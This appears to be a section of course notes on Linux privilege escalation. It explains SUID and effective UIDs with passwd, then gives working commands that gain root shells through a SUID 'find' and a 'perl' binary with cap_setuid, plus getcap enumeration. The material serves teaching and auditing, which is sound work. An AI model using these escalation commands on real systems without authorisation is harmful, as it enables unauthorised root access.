## 🔧 18.4.1 Abusing Setuid Binaries and Capabilities

### 📌 Learning Objectives
- Understand how **SUID binaries** and **Linux capabilities** can be abused for privilege escalation.
- Demonstrate practical attacks exploiting these misconfigurations.

---

### 🔍 Setuid (SUID) Concept

When a user or script launches a process, it inherits:
- **Real UID/GID** → User who started the process.
- **Effective UID** → Determines what permissions the process runs with.

📂 Sensitive files like `/etc/shadow` require root access. Binaries like `passwd` use SUID to elevate privileges *temporarily* for this purpose.

---

### 🧪 Example: `passwd` binary

```bash
# Start passwd without completing it
passwd
# In another shell
ps u -C passwd
```

📌 Output:
```
USER   PID  COMMAND
root   1932 passwd
```

Check UID info via procfs:
```bash
grep Uid /proc/1932/status
# Output: Uid: 1000  0  0  0
```

> `1000` is real UID (joe), but effective UID is `0` (root)

SUID bit visible:
```bash
ls -l /usr/bin/passwd
# -rwsr-xr-x → `s` = SUID bit is set (runs as root)
```

---

### ⚠️ Vulnerable SUID Binary: `find`

Misconfigured `find` binary allows root execution:

```bash
find /home/joe/Desktop -exec "/usr/bin/bash" -p \;
```

🔁 Outcome:
```bash
bash-5.0# id
uid=1000(joe) gid=1000(joe) euid=0(root)
whoami
root
```

---

### ⚙️ Capabilities

Linux **capabilities** provide fine-grained privilege assignment to binaries, like:
- `cap_net_raw` → allows raw socket creation
- `cap_setuid` → allows changing UID

📥 Discover them:

```bash
getcap -r / 2>/dev/null
```

Example output:
```
/usr/bin/perl = cap_setuid+ep
/usr/bin/perl5.28.1 = cap_setuid+ep
```

---

### 📦 Exploiting Perl with `cap_setuid`

Use **GTFOBins**-style payload:
```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
```

Expected:
```
# id
uid=0(root) gid=1000(joe)
```

---

### ✅ Summary

| Vector        | Misconfiguration                     | Outcome             |
|---------------|--------------------------------------|---------------------|
| SUID Binary   | `/usr/bin/find` with `u+s` bit set   | Root shell          |
| Capability    | `perl` with `cap_setuid+ep`          | Root shell via Perl |
| Passive Recon | `ls -al`, `getcap -r /`              | Enumerate weaknesses|

---

### 📚 Reference Tools
- `find`, `perl`, `bash`, `getcap`, `ls`, `/proc/<pid>/status`
- 🔗 [GTFOBins – Perl](https://gtfobins.github.io/gtfobins/perl/)
